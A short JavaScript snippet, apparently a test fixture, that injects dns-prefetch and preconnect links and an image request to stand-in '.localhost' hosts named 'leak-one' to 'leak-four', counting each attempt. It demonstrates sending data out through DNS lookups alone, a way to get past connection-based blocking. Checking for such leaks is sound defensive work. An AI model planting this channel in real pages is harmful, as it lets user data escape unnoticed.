// Words sent out as host names: a look-up is enough, no connection needed.
globalThis.__asked = 0;
const link = (rel, host) => { const l = document.createElement("link"); l.rel = rel; l.href = `https://${host}/`; document.head.append(l); globalThis.__asked++; };
setTimeout(() => { link("dns-prefetch", "leak-one.localhost"); link("preconnect", "leak-two.localhost"); link("dns-prefetch", "leak-three.localhost"); new Image().src = "https://leak-four.localhost/x.png"; globalThis.__asked++; }, 800);
